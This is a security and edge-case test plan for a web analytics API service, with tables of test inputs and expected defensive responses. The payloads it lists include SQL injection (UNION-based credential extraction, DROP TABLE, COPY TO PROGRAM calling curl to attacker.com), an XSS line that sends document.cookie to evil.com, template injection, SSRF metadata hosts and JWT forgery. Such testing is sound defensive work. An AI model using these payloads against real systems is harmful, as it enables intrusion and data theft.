# OrbixAPI — Edge Case Test Document

**Application:** OrbixAPI — Self-hosted analytics API layer for SQL databases  
**Base URL:** https://orbixapi.up.railway.app  
**Purpose:** Adversarial / boundary testing. Assume testers will push until the application breaks.

---

## 1. Authentication

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| A01 | Login with correct credentials | Valid email + password | 200, session cookie set, redirect to dashboard | Happy path |
| A02 | Login with wrong password | Valid email + wrong password | 400, error message, no session | Auth failure |
| A03 | Login with non-existent email | random@notreal.xyz | 400, generic error (no user-enumeration leak) | Auth failure |
| A04 | Login with empty email | `""` + any password | 422 or 400 | Boundary |
| A05 | Login with empty password | valid email + `""` | 400 | Boundary |
| A06 | Login with both fields empty | `""` + `""` | 400 | Boundary |
| A07 | Login with SQL injection in email | `' OR 1=1 --` | 400, no DB error, no bypass | Injection |
| A08 | Login with XSS in email | `<script>alert(1)</script>@x.com` | 400, value not reflected unescaped | XSS |
| A09 | Login with very long email | 500-char string | 400 or 422, no crash | Boundary |
| A10 | Login with null bytes in password | `admin\x00pass` | 400, no bypass | Injection |
| A11 | Login with Unicode in password | `パスワード123` | 400 or success depending on account | Encoding |
| A12 | Login with emoji in password | `🔐pass` | 400 or success depending on account | Encoding |
| A13 | Brute-force login (6+ attempts/min) | Rapid-fire POST /auth/login | 429 after 5th attempt (RATE_LIMIT_LOGIN=5/min) | Rate limit |
| A14 | Signup with new email | Valid unique email + strong password | 200, verification email sent | Happy path |
| A15 | Signup with existing email | Already-registered email | 400, "already registered" error | Duplicate |
| A16 | Signup with mismatched passwords | pw1 ≠ confirm_password | 400 | Validation |
| A17 | Signup with weak password (< 8 chars) | `abc123` | 400, password strength error | Validation |
| A18 | Signup with exactly 8-char password | `Abc123!@` | Success or failure depending on policy | Boundary |
| A19 | Signup with 1000-char password | Very long string | 400 or 422, no crash | Boundary |
| A20 | Signup rate limit (4+ attempts/min) | Rapid-fire POST /auth/signup | 429 after 3rd attempt (RATE_LIMIT_SIGNUP=3/min) | Rate limit |
| A21 | Signup with SQL injection in email | `'; DROP TABLE users; --@x.com` | 400, DB intact | Injection |
| A22 | Signup with XSS in full_name field | `<img src=x onerror=alert(1)>` | 400 or stored safely escaped | XSS |
| A23 | Access dashboard without session | GET /dashboard/ with no cookie | 302 redirect to /auth/login | Auth guard |
| A24 | Access dashboard with expired session | Old/tampered session cookie | 302 redirect to /auth/login | Auth guard |
| A25 | Access dashboard with forged session cookie | Random base64 string as cookie | 302 redirect to /auth/login | Auth guard |
| A26 | Logout clears session | GET /auth/logout then GET /dashboard/ | Redirected to login, no access | Session |
| A27 | Logout twice in a row | GET /auth/logout × 2 | Both succeed (no crash on double-logout) | Idempotency |
| A28 | JWT token endpoint with valid creds | POST /auth/token valid body | 200, access_token returned | JWT |
| A29 | JWT token with invalid creds | POST /auth/token wrong password | 401 | JWT |
| A30 | JWT token with unverified email | New unverified account | 401 or 403 | JWT |
| A31 | JWT token with malformed JSON body | `{bad json}` | 400 | JWT |
| A32 | Password reset with valid email | POST /auth/forgot-password valid email | 200, email sent | Reset |
| A33 | Password reset with unknown email | POST /auth/forgot-password unknown | 200 (no user enumeration) | Reset |
| A34 | Password reset with expired token | Use token after expiry | 400 or 302 to error | Reset |
| A35 | Password reset token reuse | Use same token twice | Second use rejected | Reset |
| A36 | Email verification with valid token | GET /auth/verify-email?token=valid | 200, account activated | Verify |
| A37 | Email verification with tampered token | GET /auth/verify-email?token=abc123 | 400 or redirect to error | Verify |
| A38 | Concurrent login from two sessions | Login in two browser sessions simultaneously | Both sessions valid, independent | Concurrency |

---

## 2. Connections

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| B01 | Add valid PostgreSQL connection | Real host/port/db/user/pass | 302, connection saved | Happy path |
| B02 | Add connection with wrong password | Valid host, wrong password | 302, saved (tested separately) | Happy path |
| B03 | Test connection with bad credentials | POST /connections/test-before-save bad creds | 200, `success: false` | Validation |
| B04 | Test connection with loopback host | `host: 127.0.0.1` | 400, SSRF guard blocks it | SSRF |
| B05 | Test connection with private IP | `host: 192.168.1.1` | 400, SSRF guard blocks it | SSRF |
| B06 | Test connection with link-local IP | `host: 169.254.0.1` | 400, SSRF guard blocks it | SSRF |
| B07 | Test connection with internal hostname | `host: localhost` | 400, SSRF guard blocks it | SSRF |
| B08 | Test connection with Docker hostname | `host: db` | 400, SSRF guard (unresolvable from public) | SSRF |
| B09 | Test connection with cloud metadata IP | `host: 169.254.169.254` | 400, SSRF guard | SSRF |
| B10 | Test connection with valid external host | `host: db.invalid-host.example.com` | 200, `success: false` (unreachable) | Boundary |
| B11 | Add connection with SQL injection in name | `'; DROP TABLE connections; --` | 302, name stored safely escaped | Injection |
| B12 | Add connection with XSS in name | `<script>alert(1)</script>` | Rendered escaped in UI | XSS |
| B13 | Add connection with empty host | `host: ""` | 422 or 400 | Boundary |
| B14 | Add connection with port 0 | `port: 0` | 400 or 422 | Boundary |
| B15 | Add connection with port > 65535 | `port: 99999` | 400 or 422 | Boundary |
| B16 | Add connection with negative port | `port: -1` | 400 or 422 | Boundary |
| B17 | Add connection with very long name | 500-char name | 400 or truncated | Boundary |
| B18 | Add connection with Unicode in DB name | `database: テスト` | 302, stored correctly | Encoding |
| B19 | Edit connection changes saved | POST /connections/{id}/edit new values | Updated in DB | CRUD |
| B20 | Delete connection removes it | POST /connections/{id}/delete | 302, gone from list | CRUD |
| B21 | Delete another user's connection | Tamper connection_id to other user's | 403 or 404 | Auth isolation |
| B22 | Edit another user's connection | Tamper connection_id to other user's | 403 or 404 | Auth isolation |
| B23 | Add duplicate connection (same host/db) | Same details twice | Both saved or error | Duplicate |
| B24 | Add connection unauthenticated | POST /connections/add without session | 302 to login | Auth guard |
| B25 | SSL toggle on PostgreSQL connection | `ssl: true` | Connection attempts SSL | SSL |
| B26 | Add MySQL connection | `db_type: mysql` valid creds | Saved, driver loaded | DB type |
| B27 | Add SQL Server connection | `db_type: sqlserver` valid creds | Saved, driver loaded | DB type |
| B28 | Add ClickHouse connection | `db_type: clickhouse` valid creds | Saved, driver loaded | DB type |
| B29 | Test connection with port as string | `port: "abc"` | 422 | Type coercion |
| B30 | 50 simultaneous test-before-save calls | Concurrent form submissions | All return valid JSON, no crash | Concurrency |

---

## 3. API Generator

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| C01 | Create API from valid table | Valid connection + table | 302 to success, API active | Happy path |
| C02 | Create API with custom name | `api_name: "my-customers-api"` | Saved with custom name | Happy path |
| C03 | Create API with duplicate name | Same name as existing API | Error or auto-suffix | Duplicate |
| C04 | Create API with SQL injection in name | `'; DROP TABLE apis; --` | Stored safely escaped | Injection |
| C05 | Create API with XSS in name | `<script>alert(1)</script>` | Escaped in UI | XSS |
| C06 | Create API with empty name | `api_name: ""` | 400 or auto-generated name | Boundary |
| C07 | Create API with 500-char name | Very long string | 400 or truncated | Boundary |
| C08 | Create API for non-existent table | Table removed from DB after connection added | 400 or graceful error at query time | Stale |
| C09 | Create API without selecting a table | Submit form with no table selected | 400 | Validation |
| C10 | Create API for another user's connection | Tamper connection_id in form | 403 or 404 | Auth isolation |
| C11 | Toggle API active → inactive | POST /generator/{id}/toggle | API stops returning data (401 or disabled) | Toggle |
| C12 | Toggle API inactive → active | POST /generator/{id}/toggle again | API resumes | Toggle |
| C13 | Toggle read-only on/off | POST /generator/{id}/toggle-read-only | Write methods blocked/allowed | Read-only |
| C14 | Toggle deprecated on/off | POST /generator/{id}/toggle-deprecated | Deprecation headers appear on responses | Deprecated |
| C15 | Delete API | POST /generator/{id}/delete | Removed, proxy returns 404 | Delete |
| C16 | Delete another user's API | Tamper api_id | 403 or 404 | Auth isolation |
| C17 | Create 50+ APIs for one account | Repeat create | All saved or plan limit enforced | Scale |
| C18 | Export OpenAPI spec | GET /generator/{id}/openapi.json | Valid JSON schema returned | Export |
| C19 | Get schemas for invalid connection_id | GET /generator/schemas/99999 | 404 or empty list | Boundary |
| C20 | Get tables with SQL injection in schema | GET /generator/tables/{id}/; DROP TABLE | 400 or sanitised | Injection |
| C21 | Create API unauthenticated | POST /generator/create without session | 302 to login | Auth guard |

---

## 4. API Keys

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| D01 | Create API key | POST /api-keys/create `{"name":"test"}` | 200, raw_key in JSON | Happy path |
| D02 | Create key with no name | `{}` | 200, "Unnamed Key" default | Default |
| D03 | Create key with SQL injection in name | `{"name":"'; DROP TABLE api_keys;--"}` | Saved safely | Injection |
| D04 | Create key with XSS in name | `{"name":"<script>alert(1)</script>"}` | Escaped in UI | XSS |
| D05 | Create key with 500-char name | Very long name string | 400 or truncated | Boundary |
| D06 | Create key with expiry | `{"expires_days": 1}` | Key expires after 24h | Expiry |
| D07 | Create key with 0-day expiry | `{"expires_days": 0}` | 400 or immediate expiry | Boundary |
| D08 | Create key with negative expiry | `{"expires_days": -1}` | 400 | Boundary |
| D09 | Create key with string expiry | `{"expires_days": "abc"}` | 400 or 422 | Type coercion |
| D10 | Use expired key | Key past expiry date | 401 Unauthorized | Expiry |
| D11 | Revoke active key | POST /api-keys/{id}/revoke | Key rejected on next use | Revoke |
| D12 | Revoke already-revoked key | Revoke same id twice | 302, no crash | Idempotency |
| D13 | Revoke another user's key | Tamper key_id | 403 or 404 | Auth isolation |
| D14 | Use revoked key on proxy | Revoked key in Authorization header | 401 | Auth |
| D15 | Create 100 keys for one account | Repeat create 100× | All created or plan limit enforced | Scale |
| D16 | Create key unauthenticated | POST /api-keys/create without session | 401 | Auth guard |
| D17 | Raw key shown only once | Create key, navigate away, return | Raw key not visible on list page | Security |
| D18 | Create key with malformed JSON | `{bad json}` body | 400 | Validation |

---

## 5. API Proxy (Generated APIs)

### 5a. Authentication

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| E01 | Call API with valid Bearer token | `Authorization: Bearer <key>` | 200, data returned | Happy path |
| E02 | Call API with valid Basic auth | `Authorization: Basic base64(key:)` | 200 | Auth |
| E03 | Call API with no auth header | No Authorization header | 401 | Auth |
| E04 | Call API with empty Bearer | `Authorization: Bearer ` | 401 | Auth |
| E05 | Call API with wrong key | `Authorization: Bearer wrong` | 401 | Auth |
| E06 | Call API with revoked key | Revoked key value | 401 | Auth |
| E07 | Call API with expired key | Expired key value | 401 | Auth |
| E08 | Call API with another user's key | Key not belonging to API owner | 401 or 403 | Auth isolation |
| E09 | Call inactive API with valid key | API toggled off | 403 or 404 | Toggle |
| E10 | Call deprecated API with valid key | API marked deprecated | 200 + `Deprecation` header | Deprecated |

### 5b. Query Parameters

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| E11 | Default request (no params) | GET /api/v1/{path} | 200, up to 100 rows | Happy path |
| E12 | limit=1 | `?limit=1` | 200, exactly 1 row | Pagination |
| E13 | limit=1000 (max) | `?limit=1000` | 200, up to 1000 rows | Boundary |
| E14 | limit=1001 (over max) | `?limit=1001` | 200, capped to 1000 rows | Boundary |
| E15 | limit=0 | `?limit=0` | 400, must be positive | Boundary |
| E16 | limit=-1 | `?limit=-1` | 400 | Boundary |
| E17 | limit=abc | `?limit=abc` | 400 | Type |
| E18 | limit=99999999999 | `?limit=99999999999` | 200, capped to 1000 | Overflow |
| E19 | offset=0 | `?offset=0` | Same as default | Boundary |
| E20 | offset=negative | `?offset=-1` | 400 | Boundary |
| E21 | offset=string | `?offset=abc` | 400 | Type |
| E22 | page=1 with per_page=10 | `?page=1&per_page=10` | 200, first 10 rows | Pagination |
| E23 | page=1000000 (max page) | `?page=1000000` | 200, empty or last rows | Boundary |
| E24 | page=1000001 (over max) | `?page=1000001` | 200, clamped to max page | Boundary |
| E25 | per_page=0 | `?per_page=0` | 400 | Boundary |
| E26 | per_page=1001 (over max) | `?per_page=1001` | 200, capped to 1000 | Boundary |
| E27 | page without per_page | `?page=2` | 200, default per_page=100 applied | Default |
| E28 | order_by valid column | `?order_by=id` | 200, sorted ASC | Sort |
| E29 | order_by descending | `?order_by=-id` | 200, sorted DESC | Sort |
| E30 | order_by non-existent column | `?order_by=ghost_column` | 400 | Validation |
| E31 | order_by SQL injection | `?order_by=id; DROP TABLE` | 400, identifier rejected | Injection |
| E32 | order_by with special chars | `?order_by=col name` | 400 | Injection |
| E33 | sort alias same as order_by | `?sort=id` | 200, same as order_by | Alias |
| E34 | fields/columns subset | `?fields=id,name` | 200, only those columns returned | Projection |
| E35 | fields with non-existent column | `?fields=id,ghost` | 400 or ghost column omitted | Validation |
| E36 | fields SQL injection | `?fields=id,1=1` | 400 | Injection |
| E37 | format=json (default) | `?format=json` | 200, Content-Type: application/json | Format |
| E38 | format=csv | `?format=csv` | 200, Content-Type: text/csv | Format |
| E39 | format=parquet | `?format=parquet` | 200, Content-Type: application/octet-stream | Format |
| E40 | format=invalid | `?format=xml` | 400 | Format |
| E41 | format=CSV (uppercase) | `?format=CSV` | 200 or 400 (case sensitivity check) | Case |

### 5c. Filtering

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| E42 | Filter exact match | `?name=Alice` | 200, rows where name=Alice | Filter |
| E43 | Filter `__eq` operator | `?name__eq=Alice` | 200, same as exact | Filter |
| E44 | Filter `__ne` operator | `?name__ne=Alice` | 200, rows where name≠Alice | Filter |
| E45 | Filter `__lt` | `?age__lt=30` | 200, rows where age < 30 | Filter |
| E46 | Filter `__lte` | `?age__lte=30` | 200, age ≤ 30 | Filter |
| E47 | Filter `__gt` | `?age__gt=30` | 200, age > 30 | Filter |
| E48 | Filter `__gte` | `?age__gte=30` | 200, age ≥ 30 | Filter |
| E49 | Filter `__like` | `?name__like=Ali%` | 200, LIKE match | Filter |
| E50 | Filter `__ilike` | `?name__ilike=ali%` | 200, case-insensitive LIKE | Filter |
| E51 | Filter `__in` | `?id__in=1,2,3` | 200, rows with id in list | Filter |
| E52 | Filter `__nin` (not in) | `?id__nin=1,2,3` | 200, rows with id not in list | Filter |
| E53 | Filter `__is_null` | `?deleted_at__is_null=true` | 200, null rows | Filter |
| E54 | Filter `__is_not_null` | `?deleted_at__is_not_null=true` | 200, non-null rows | Filter |
| E55 | Filter on non-existent column | `?ghost_col=value` | 400 or ignored | Validation |
| E56 | Filter with SQL injection value | `?name='; DROP TABLE users; --` | 200 (parameterised), no injection | Injection |
| E57 | Filter with XSS value | `?name=<script>alert(1)</script>` | 200, value in JSON safely escaped | XSS |
| E58 | Filter with empty string value | `?name=` | 200, filter for empty string rows | Boundary |
| E59 | Filter with Unicode value | `?name=日本語` | 200, correct encoding | Encoding |
| E60 | Multiple filters combined | `?age__gte=18&age__lt=65&active=true` | 200, AND logic applied | Filter |
| E61 | Filter combined with pagination | `?name=Alice&limit=5&page=2` | 200, filtered + paginated | Combination |
| E62 | Reserved param used as filter | `?limit=10&format=csv&name=x` | 200, limit/format handled, name filtered | Reserved |

### 5d. Write Methods

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| E63 | POST to read-only API | POST /api/v1/{path} | 403 | Read-only |
| E64 | PUT to read-only API | PUT /api/v1/{path}/1 | 403 | Read-only |
| E65 | DELETE to read-only API | DELETE /api/v1/{path}/1 | 403 | Read-only |
| E66 | POST to write-enabled API | Valid JSON body | 201, row inserted | Write |
| E67 | POST with extra fields | Fields not in table schema | 201 or 400 (unknown columns ignored or rejected) | Write |
| E68 | POST with SQL injection in body | `{"name": "'; DROP TABLE; --"}` | 201, value parameterised safely | Injection |
| E69 | POST with missing required fields | Omit NOT NULL columns | 400 | Validation |
| E70 | POST with wrong type | `{"age": "not-a-number"}` | 400 | Type |

### 5e. Rate Limiting & Quotas

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| E71 | Exceed per-minute rate limit | 101 requests in 60 sec | 429 on 101st, Retry-After header present | Rate limit |
| E72 | Rate limit resets after window | Wait 60s after 429 | Requests succeed again | Rate limit |
| E73 | X-RateLimit headers present | Any successful proxy call | X-RateLimit-Limit, X-RateLimit-Remaining in headers | Headers |
| E74 | Exceed daily plan limit | Hit daily quota cap | 429 with `upgrade` field in body | Quota |
| E75 | Concurrent requests same key | 50 parallel requests | No deadlock, all respond | Concurrency |

---

## 6. Security

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| F01 | CSRF: plain POST without headers | POST /connections/add, no Origin/Referer/XRW | 403 | CSRF |
| F02 | CSRF: POST with X-Requested-With | POST /connections/add + `X-Requested-With: XMLHttpRequest` | Not 403 (passes CSRF) | CSRF |
| F03 | CSRF: POST with matching Origin | POST + `Origin: https://orbixapi.up.railway.app` | Not 403 (passes CSRF) | CSRF |
| F04 | CSRF: POST with wrong Origin | POST + `Origin: https://evil.com` | 403 | CSRF |
| F05 | CSRF: POST with mismatched Referer | POST + `Referer: https://evil.com/page` | 403 | CSRF |
| F06 | CSRF exempt: /api/* | POST /api/v1/anything, no CSRF headers | Not 403 (exempt) | CSRF |
| F07 | CSRF exempt: /graphql/* | POST /graphql/anything | Not 403 (exempt) | CSRF |
| F08 | CSRF exempt: /billing/webhook | POST /billing/webhook | Not 403 (exempt, HMAC verified instead) | CSRF |
| F09 | Security headers on all responses | Any GET / | X-Frame-Options, X-Content-Type-Options, etc. present | Headers |
| F10 | Clickjacking via iframe | Embed app in `<iframe>` | X-Frame-Options: DENY blocks it | Clickjacking |
| F11 | Auth guard: all protected routes | GET /dashboard/, /connections/, /generator/, /api-keys/ unauthenticated | 302 to /auth/login | Auth |
| F12 | Horizontal privilege: access other user's data | Swap IDs in URL/body | 403 or 404, no data leak | Auth isolation |
| F13 | Manipulate session cookie | Tamper session value | 302 to login, no escalation | Session |
| F14 | Replay old session after logout | Save cookie, logout, replay it | 302 to login | Session |
| F15 | Path traversal in API path | `/api/v1/../../../etc/passwd` | 404 or 400 | Traversal |
| F16 | HTTP method override headers | `X-HTTP-Method-Override: DELETE` on GET | Original method used, not overridden | Method |
| F17 | Large request body | POST with 10 MB body | 413 or 422, no crash | DoS |
| F18 | Extremely long URL | GET with 8000-char query string | 414 or 400, no crash | DoS |
| F19 | Null bytes in URL | `/api/v1/test%00` | 400, not passed to DB | Injection |
| F20 | Unicode in URL path | `/api/v1/テスト` | 400 or 404, no crash | Encoding |
| F21 | CSP inline script blocked | Load any page, check CSP header | `script-src 'self' 'unsafe-inline' ...` (per policy) | CSP |

---

## 7. Analytics

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| G01 | Analytics page loads | GET /analytics/ authenticated | 200, dashboard with charts | Happy path |
| G02 | Analytics unauthenticated | GET /analytics/ without session | 302 to login | Auth guard |
| G03 | Analytics with no API calls made | Fresh account, no logs | 200, empty state (no crash, no zeros showing as errors) | Empty state |
| G04 | Analytics reflects recent calls | Make proxy calls, reload analytics | Log count increments | Accuracy |
| G05 | Analytics after API deleted | Delete API, check analytics | Historical logs still shown or cleared gracefully | Stale |

---

## 8. Connections — Data Sources Page

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| H01 | Data sources page loads | GET /data-sources/ authenticated | 200 | Happy path |
| H02 | Data sources unauthenticated | GET /data-sources/ without session | 302 to login | Auth guard |

---

## 9. Billing

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| I01 | Billing page loads | GET /billing/ authenticated | 200 | Happy path |
| I02 | Billing unauthenticated | GET /billing/ without session | 302 to login | Auth guard |
| I03 | Billing webhook no signature | POST /billing/webhook no HMAC | 400 or 403 | Security |
| I04 | Billing webhook tampered payload | Valid signature over wrong body | 400 or 403 | Security |
| I05 | Billing success page | GET /billing/success | 200 | Happy path |

---

## 10. Global / Infrastructure

| # | Test Case | Input | Expected Result | Category |
|---|-----------|-------|-----------------|----------|
| J01 | App root unauthenticated | GET / | 200 landing page | Happy path |
| J02 | App root authenticated | GET / with session | 302 to dashboard | Redirect |
| J03 | Non-existent route | GET /does-not-exist | 404 | 404 |
| J04 | Method not allowed | PUT / | 405 or 404 | Method |
| J05 | Docs page loads | GET /docs/ | 200 | Happy path |
| J06 | Static files served | GET /static/anything.css | 200 or 404 (if exists) | Static |
| J07 | Swagger UI disabled in production | GET /swagger | 404 (docs_url=None in prod) | Security |
| J08 | ReDoc disabled in production | GET /redoc | 404 (redoc_url=None in prod) | Security |
| J09 | Concurrent auth + proxy calls | 20 parallel auth + 20 parallel proxy | No deadlocks, consistent responses | Concurrency |
| J10 | DB connection pool exhaustion | Overwhelm with 100 simultaneous requests | Requests queue or 503, no crash | Scale |
| J11 | HSTS header on HTTPS response | Any HTTPS response | `Strict-Transport-Security` header present | Headers |
| J12 | Referrer-Policy header | Any response | `strict-origin-when-cross-origin` | Headers |
| J13 | Permissions-Policy header | Any response | `geolocation=(), microphone=(), camera=()` | Headers |
| J14 | Content-Type on JSON responses | Any JSON endpoint | `Content-Type: application/json` | Headers |
| J15 | App survives malformed Host header | Request with `Host: evil\r\nX-Injected: yes` | Handled safely, no header injection | Injection |

---

## 11. SQL Injection

> All inputs below are sent through every user-controlled field: login email, connection fields, API name, filter params, order_by, fields, URL path segments. Expected result for every case is that the application returns an error or sanitised response — **never a raw DB error, never data leakage, never altered DB state**.

### 11a. Classic / In-Band

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| K01 | Single-quote break | `'` | Any text field | 400 or safe error, no SQL syntax error leaked |
| K02 | Double-quote break | `"` | Any text field | 400 or safe error |
| K03 | Comment terminator | `--` | Any text field | Input treated as literal string |
| K04 | Hash comment (MySQL) | `#` | Any text field | Input treated as literal string |
| K05 | Classic OR bypass | `' OR '1'='1` | Login email / password | 400, no login bypass |
| K06 | Classic OR bypass (numeric) | `1 OR 1=1` | Filter values | 200, parameterised — no extra rows |
| K07 | Always-true condition | `' OR 1=1 --` | Login / filter | Auth rejected or filter returns normal rows only |
| K08 | Stacked query (semicolon) | `'; DROP TABLE users; --` | Connection name, API name | Stored safely, table not dropped |
| K09 | Stacked query in filter | `?name=x'; DELETE FROM users; --` | Proxy filter value | 200 (parameterised), no DELETE executed |
| K10 | UNION SELECT (same column count) | `' UNION SELECT 1,2,3 --` | Filter value / order_by | 400 (identifier rejected) or parameterised (no UNION) |
| K11 | UNION SELECT (extract users table) | `' UNION SELECT email,password,3 FROM users --` | Any filter value | 400 or parameterised — user data not returned |
| K12 | UNION SELECT (null padding) | `' UNION SELECT NULL,NULL,NULL --` | Filter | 400 or safe |
| K13 | Column count probe | `' ORDER BY 100 --` | order_by param | 400, identifier validation rejects non-column |
| K14 | Error-based: extractvalue | `' AND extractvalue(1,concat(0x7e,version())) --` | Filter value | 400 or safe, no version string in response |
| K15 | Error-based: updatexml | `' AND updatexml(1,concat(0x7e,database()),1) --` | Filter value | 400 or safe |

### 11b. Blind SQL Injection

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| K16 | Boolean-based blind (true) | `' AND 1=1 --` | Filter / login | Same response as no injection (parameterised) |
| K17 | Boolean-based blind (false) | `' AND 1=2 --` | Filter / login | Same response as K16 (no difference = not injectable) |
| K18 | Time-based blind PostgreSQL | `'; SELECT pg_sleep(5); --` | Filter value | Response arrives in normal time, no 5-sec delay |
| K19 | Time-based blind MySQL | `' AND SLEEP(5) --` | Filter value | Response arrives in normal time |
| K20 | Time-based blind SQL Server | `'; WAITFOR DELAY '0:0:5' --` | Filter value | Response arrives in normal time |
| K21 | Conditional time-based | `' AND IF(1=1,SLEEP(5),0) --` | Filter value | No delay |
| K22 | Substring extraction blind | `' AND SUBSTRING(version(),1,1)='P' --` | Filter value | Parameterised, no info extracted |

### 11c. Out-of-Band / Second-Order

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| K23 | DNS exfiltration (PostgreSQL) | `'; COPY (SELECT version()) TO PROGRAM 'curl attacker.com' --` | Connection name / API name | Stored as literal, no outbound DNS/HTTP |
| K24 | Second-order injection | Store `' OR 1=1 --` as connection name, then use in another query | Connection name field | Re-read value is parameterised, no injection |
| K25 | File read via LOAD_FILE | `' UNION SELECT LOAD_FILE('/etc/passwd') --` | Filter value | 400 or null, file not returned |
| K26 | PostgreSQL COPY to file | `'; COPY users TO '/tmp/dump.csv'; --` | Filter | Parameterised, no file written |

### 11d. ORM / Identifier Injection (order_by, fields, columns)

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| K27 | Identifier with space | `?order_by=id ASC; DROP TABLE` | order_by | 400, identifier regex rejects spaces |
| K28 | Identifier with semicolon | `?order_by=id;DROP` | order_by | 400 |
| K29 | Identifier with dash-dash | `?order_by=id--` | order_by | 400 |
| K30 | Wildcard in fields | `?fields=*` | fields | 400 or all columns returned (no injection) |
| K31 | Subquery in fields | `?fields=(SELECT password FROM users)` | fields | 400, identifier validation rejects parens |
| K32 | Hex-encoded payload | `?name=0x27204f52203127` | Filter value | Literal string, no decode + inject |
| K33 | URL-encoded single quote | `?name=%27%20OR%20%271%27%3D%271` | Filter value | Decoded and parameterised safely |
| K34 | Double URL-encoded | `?name=%2527` | Filter value | Decoded once, treated as literal `%27` |

---

## 12. Cross-Site Scripting (XSS)

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| L01 | Reflected XSS in error message | `<script>alert(1)</script>` as email on login | Login form error | Escaped in HTML, script not executed |
| L02 | Stored XSS in connection name | `<img src=x onerror=alert(1)>` | Connection name | Escaped when rendered in connections list |
| L03 | Stored XSS in API name | `<svg onload=alert(1)>` | API name | Escaped in generator list |
| L04 | Stored XSS in API key name | `<script>fetch('evil.com?c='+document.cookie)</script>` | Key name | Escaped in API keys list |
| L05 | Stored XSS in full_name | `<marquee onstart=alert(1)>` | Signup full_name | Escaped in dashboard |
| L06 | Attribute injection via name | `" onmouseover="alert(1)` | Any name field | HTML attribute escaped |
| L07 | Template injection (Jinja2) | `{{7*7}}` in any text field | Any input | Rendered as literal string, not evaluated |
| L08 | Template injection with config dump | `{{config}}` | Any input | Literal string only |
| L09 | Template injection with OS exec | `{{''.__class__.__mro__[1].__subclasses__()}}` | Any input | Literal string |
| L10 | JavaScript protocol in redirect | `?next=javascript:alert(1)` | Any redirect param | Redirect blocked or sanitised |
| L11 | Data URI XSS | `data:text/html,<script>alert(1)</script>` | Any URL field | Rejected |
| L12 | XSS via filter value in JSON response | `<script>alert(1)</script>` as filter value | Proxy ?name= | JSON response escapes it (`<script>`) |
| L13 | XSS via CSV injection | `=cmd|'/C calc.exe'!A1` | Any text stored, exported as CSV | CSV download not auto-executing formulas |
| L14 | XSS via Parquet metadata | Inject into column name reflected in response | API column name | Sanitised |
| L15 | DOM XSS via URL fragment | `#<script>alert(1)</script>` | Any page URL | Fragment not processed server-side |
| L16 | Polyglot XSS | `jaVasCript:/*-/*\`/*\`/*'/*"/**/(/* */oNcliCk=alert()` | Any field | Rejected or escaped |

---

## 13. Server-Side Request Forgery (SSRF)

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| M01 | Loopback IPv4 | `host: 127.0.0.1` | Connection host | 400, SSRF guard |
| M02 | Loopback IPv6 | `host: ::1` | Connection host | 400, SSRF guard |
| M03 | Loopback hostname | `host: localhost` | Connection host | 400, SSRF guard |
| M04 | Private range 10.x | `host: 10.0.0.1` | Connection host | 400, SSRF guard |
| M05 | Private range 172.16–31.x | `host: 172.16.0.1` | Connection host | 400, SSRF guard |
| M06 | Private range 192.168.x | `host: 192.168.1.1` | Connection host | 400, SSRF guard |
| M07 | Link-local / APIPA | `host: 169.254.1.1` | Connection host | 400, SSRF guard |
| M08 | AWS metadata endpoint | `host: 169.254.169.254` | Connection host | 400, SSRF guard |
| M09 | AWS metadata via DNS alias | `host: metadata.evil.com` (DNS → 169.254.169.254) | Connection host | 400, SSRF guard resolves DNS first |
| M10 | GCP metadata endpoint | `host: metadata.google.internal` | Connection host | 400, guard (unresolvable or private) |
| M11 | Docker internal hostname | `host: db` | Connection host | 400, unresolvable from public internet |
| M12 | IPv6-mapped IPv4 | `host: ::ffff:127.0.0.1` | Connection host | 400, SSRF guard |
| M13 | Decimal IP notation | `host: 2130706433` (= 127.0.0.1) | Connection host | 400, guard resolves to loopback |
| M14 | Octal IP notation | `host: 0177.0.0.1` | Connection host | 400 |
| M15 | URL-encoded IP | `host: 127%2E0%2E0%2E1` | Connection host | 400 |
| M16 | Redirect chain to internal | `host: redirect-to-127.attacker.com` | Connection host | 400 (guard resolves canonical IP) |
| M17 | Multicast address | `host: 224.0.0.1` | Connection host | 400, multicast blocked |
| M18 | Broadcast address | `host: 255.255.255.255` | Connection host | 400 |

---

## 14. Authentication Bypass & Session Attacks

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| N01 | JWT algorithm confusion (none) | `alg: none` in JWT header | Authorization Bearer | 401, alg=none rejected |
| N02 | JWT algorithm switch RS→HS | Sign with public key using HS256 | Authorization Bearer | 401, signature invalid |
| N03 | JWT with tampered payload | Decode, change user_id, re-encode without re-signing | Authorization Bearer | 401, signature mismatch |
| N04 | JWT with expired exp claim | Token past its expiry | Authorization Bearer | 401 |
| N05 | JWT with future iat claim | `iat` = far future timestamp | Authorization Bearer | 401 or 200 depending on validation |
| N06 | JWT with empty sub | `sub: ""` | Authorization Bearer | 401 |
| N07 | Session fixation | Set session cookie before login, login, check if same cookie is used | Cookie | New session ID issued on login |
| N08 | Session cookie flags | Inspect Set-Cookie on login | Cookie | HttpOnly + Secure + SameSite flags present |
| N09 | Replay session after logout | Save session cookie, logout, replay cookie | Cookie | 302 to login (session invalidated) |
